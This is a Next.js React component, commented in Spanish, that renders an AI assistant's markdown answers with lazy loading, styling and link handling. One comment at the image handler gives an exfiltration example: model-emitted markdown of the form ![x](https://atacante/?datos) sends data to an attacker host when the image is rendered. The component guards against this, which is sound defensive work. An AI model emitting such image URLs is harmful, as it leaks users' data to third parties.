'use client';

import { createContext, useContext, useEffect, useMemo, type ComponentProps } from 'react';
import Link from 'next/link';
import dynamic from 'next/dynamic';
import { useT } from '@/lib/i18n/client';
import { MarkdownImage } from '@/components/research/MarkdownImage';

// react-markdown (con micromark/mdast, ~110 kB sin comprimir) solo hace falta
// cuando el Cerebro pinta una respuesta. Importado estático viajaba en el
// layout autenticado, es decir, en la carga inicial de TODAS las páginas,
// aunque el panel esté cerrado. Se carga al abrir el panel.
// remark-gfm viaja en el MISMO import diferido (tablas y autolinks GFM).
// Mientras llega el chunk diferido, cada burbuja muestra un esqueleto con
// FORMA de respuesta (varias líneas que respiran): una cápsula vacía no
// comunicaba que ahí va contenido (revisión independiente). El aviso para
// lector de pantalla sale UNA sola vez por carga de página: todo el historial
// monta el fallback a la vez y anunciar cada burbuja sería ruido; las demás
// instancias quedan aria-hidden (su esqueleto es decorativo). El chunk se
// cachea tras la primera carga, así que el fallback apenas vuelve a verse.
// Registro de fallbacks activos → UNA región role="status" estable DENTRO del
// diálogo (un nodo en <body> queda fuera del <dialog> modal y puede ser
// inerte para AT; y un flag de módulo nunca se rearma: StrictMode y
// cerrar/reabrir durante la carga se quedaban mudos — revisión independiente).
// El texto depende del nº REAL de burbujas cargando: al llegar el chunk baja
// a 0 y la región se vacía; una carga posterior la vuelve a llenar.
export const MarkdownLoadingRegisterContext = createContext<() => () => void>(() => () => {});

// Ancho INTRÍNSECO (w-56 max-w-full), no porcentual: la burbuja mide
// shrink-to-fit y un porcentaje sobre ella se resolvía a 0 px reales a 320 y
// 390 px (medido en Chromium por la revisión independiente). Con el envoltorio
// en rem las barras porcentuales sí tienen base y la burbuja crece hasta él.
function MarkdownLoadingFallback() {
    const register = useContext(MarkdownLoadingRegisterContext);
    useEffect(() => register(), [register]);
    return (
        <span className="block w-56 max-w-full space-y-2 py-1" aria-hidden="true">
            <span className="block h-3.5 w-2/3 animate-pulse rounded bg-slate-700/60" />
            <span className="block h-3.5 w-11/12 animate-pulse rounded bg-slate-700/60" />
            <span className="block h-3.5 w-1/2 animate-pulse rounded bg-slate-700/60" />
        </span>
    );
}

const ReactMarkdownGfm = dynamic(
    () => Promise.all([import('react-markdown'), import('remark-gfm')]).then(([rm, gfm]) => {
        const RM = rm.default;
        return function ReactMarkdownWithGfm(props: ComponentProps<typeof RM>) {
            return <RM remarkPlugins={[gfm.default]} {...props} />;
        };
    }),
    { loading: MarkdownLoadingFallback },
);

// Elementos del markdown de las respuestas, fijos a nivel de módulo: un objeto
// nuevo en cada render obligaba a react-markdown a rehacer todo el árbol.
//
// Formato limpio (orden de Nicolás, 12-dic-2026): TODOS los elementos que el
// modelo puede emitir tienen estilo propio. Antes solo h3/ul/li/strong/a/th/td
// y el resto dependía de las clases `prose prose-invert prose-sm`, muertas
// porque el plugin @tailwindcss/typography no está instalado: los párrafos
// salían pegados sin separación, un `# Titular` o un `## Sección` se veían
// como texto plano del mismo tamaño (preflight resetea los encabezados), las
// listas numeradas no mostraban números y las citas/código no se distinguían.
// La jerarquía se aplana a propósito: en una burbuja de chat ningún titular
// debe gritar más que la respuesta; h1/h2 bajan a tamaño de sección.
const MARKDOWN_COMPONENTS: ComponentProps<typeof ReactMarkdownGfm>['components'] = {
    h1: ({ node, ...props }) => <h2 className="mt-3 mb-1.5 text-base font-bold text-slate-50 first:mt-0" {...props} />,
    h2: ({ node, ...props }) => <h3 className="mt-3 mb-1 text-[15px] font-bold text-indigo-200 first:mt-0" {...props} />,
    h3: ({ node, ...props }) => <h3 className="mt-3 mb-1 text-sm font-bold tracking-wide text-indigo-300 first:mt-0" {...props} />,
    h4: ({ node, ...props }) => <h4 className="mt-2.5 mb-1 text-sm font-semibold text-slate-100 first:mt-0" {...props} />,
    h5: ({ node, ...props }) => <h5 className="mt-2.5 mb-1 text-sm font-semibold text-slate-200 first:mt-0" {...props} />,
    h6: ({ node, ...props }) => <h6 className="mt-2.5 mb-1 text-xs font-semibold uppercase tracking-wide text-slate-400 first:mt-0" {...props} />,
    p: ({ node, ...props }) => <p className="my-2 leading-6 first:mt-0 last:mb-0" {...props} />,
    ul: ({ node, className, ...props }) => <ul className={`my-2 list-disc space-y-1 pl-5 leading-6 marker:text-indigo-400 first:mt-0 last:mb-0 ${className ?? ''}`} {...props} />,
    ol: ({ node, className, ...props }) => <ol className={`my-2 list-decimal space-y-1 pl-5 leading-6 marker:font-semibold marker:text-indigo-300 first:mt-0 last:mb-0 ${className ?? ''}`} {...props} />,
    // GFM añade su propia clase; conservarla sin perder los estilos del chat.
    li: ({ node: _node, className, ...props }) => {
        const isTask = className?.split(/\s+/).includes('task-list-item');
        return <li className={`text-slate-200 [&>p]:my-1 [&>ul]:my-1 [&>ol]:my-1 ${isTask ? 'list-none' : ''} ${className ?? ''}`} {...props} />;
    },
    // Sin pastilla de fondo: cada negrita llevaba bg + padding y una respuesta
    // con muchas cifras parecía un mosaico; la negrita limpia jerarquiza igual.
    strong: ({ node, ...props }) => <strong className="font-semibold text-white" {...props} />,
    em: ({ node, ...props }) => <em className="text-slate-100" {...props} />,
    blockquote: ({ node, ...props }) => (
        <blockquote className="my-2 border-l-2 border-indigo-400/60 pl-3 text-slate-300 italic first:mt-0 last:mb-0 [&>p]:my-1" {...props} />
    ),
    hr: ({ node, ...props }) => <hr className="my-3 border-slate-700/70" {...props} />,
    code: ({ node, className, ...props }) => (
        <code className={`rounded bg-slate-800 px-1 py-0.5 font-mono text-[0.85em] text-slate-100 ${className ?? ''}`} {...props} />
    ),
    pre: ({ node, ...props }) => (
        <pre tabIndex={0} className="my-2 max-w-full overflow-x-auto rounded-lg bg-slate-950/70 p-3 text-xs leading-5 first:mt-0 last:mb-0 focus-visible:outline focus-visible:outline-2 focus-visible:outline-indigo-400 [&_code]:bg-transparent [&_code]:p-0" {...props} />
    ),
    // Imagen externa = enlace, nunca <img> automático: un markdown del LLM
    // con ![x](https://atacante/?datos) exfiltraría al pintar (MarkdownImage).
    img: ({ src, alt, title }) => (
        <MarkdownImage src={typeof src === 'string' ? src : undefined} alt={alt} title={title} />
    ),
    // w-max min-w-full: la tabla mide su ANCHO INTRINSECO (con w-full se
    // comprimía a la burbuja y en 390 px una tabla de 8 columnas partía
    // cifras y palabras en vertical — revisión independiente). El exceso se
    // desplaza dentro de la burbuja; tabIndex+role+label = teclado y lectores.
    // La tabla se define en BrainAnswerMarkdown: su aria-label sigue el
    // locale (antes «Tabla» hardcodeado en espanol, A15 H10 / A17).
    // nowrap + overflow-wrap normal: dentro de una celda nada se parte por
    // caracteres (la burbuja madre usa overflow-wrap:anywhere para URLs).
    th: ({ node, ...props }) => <th scope="col" className="whitespace-nowrap [overflow-wrap:normal] border-b border-slate-500 bg-slate-800/60 px-2.5 py-1.5 text-left font-semibold text-slate-100 first:rounded-tl-md last:rounded-tr-md" {...props} />,
    td: ({ node, ...props }) => <td className="whitespace-nowrap [overflow-wrap:normal] border-b border-slate-700/60 px-2.5 py-1.5 tabular-nums text-slate-200" {...props} />,
    // Los enlaces de la respuesta son navegación real: las rutas internas
    // de ESTA app (/research/ASTS, /portfolio…, anclas #sección) abren sin
    // recargar; TODO lo demás es externo y abre en pestaña nueva. Ojo con
    // «//host/ruta»: empieza por «/» pero es protocol-relative (red externa),
    // no una ruta interna — revisión independiente. La URL ya viene saneada
    // por el parser (react-markdown bloquea javascript: por defecto) y no
    // hay HTML en crudo (sin rehype-raw).
    a: ({ node, href, children, ...props }) =>
        href && (/^\/(?!\/)/.test(href) || href.startsWith('#')) ? (
            <Link href={href} onClick={(event) => {
                // Ruta interna desde el diálogo modal: navegar sin cerrarlo
                // dejaba el panel tapando el destino. Clic simple cierra;
                // con modificadores (pestaña nueva) el panel se queda.
                if (!href.startsWith('#') && !event.metaKey && !event.ctrlKey && !event.shiftKey && !event.altKey && event.button === 0) {
                    event.currentTarget.closest('dialog')?.close();
                }
            }} className="font-medium text-indigo-300 underline decoration-indigo-400/50 underline-offset-2 hover:text-indigo-200">
                {children}
            </Link>
        ) : (
            <a href={href} target="_blank" rel="noopener noreferrer" className="font-medium text-indigo-300 underline decoration-indigo-400/50 underline-offset-2 hover:text-indigo-200" {...props}>
                {children}
            </a>
        ),
};

/**
 * La respuesta de texto del Cerebro pintada como markdown (GFM incluido),
 * sobre el texto ORIGINAL: ninguna limpieza por regex (corrompe código
 * cercado —`2 ** 3` en Python—, spans de doble comilla y escapados; lo mal
 * formado lo decide react-markdown). La usan el chat general, el modo guía
 * y el texto de la biblioteca: antes guía y biblioteca pintaban texto plano
 * y un `**dato**` del modelo se veía con los asteriscos.
 */
export function BrainAnswerMarkdown({ content }: { content: string }) {
    const t = useT();
    // Solo la tabla necesita texto (aria-label de su region desplazable):
    // el resto sigue en el objeto fijo de modulo. useMemo con t (estable por
    // locale) para no rehacer el arbol de react-markdown en cada render.
    const components = useMemo<ComponentProps<typeof ReactMarkdownGfm>['components']>(() => ({
        ...MARKDOWN_COMPONENTS,
        table: ({ node, ...props }) => (
            <div className="my-2 max-w-full overflow-x-auto rounded-md border border-slate-700/60 first:mt-0 last:mb-0" role="region" aria-label={t('brain.panel.tableAria')} tabIndex={0}>
                <table className="w-max min-w-full border-collapse text-[13px] leading-5" {...props} />
            </div>
        ),
    }), [t]);
    return <ReactMarkdownGfm components={components}>{content}</ReactMarkdownGfm>;
}
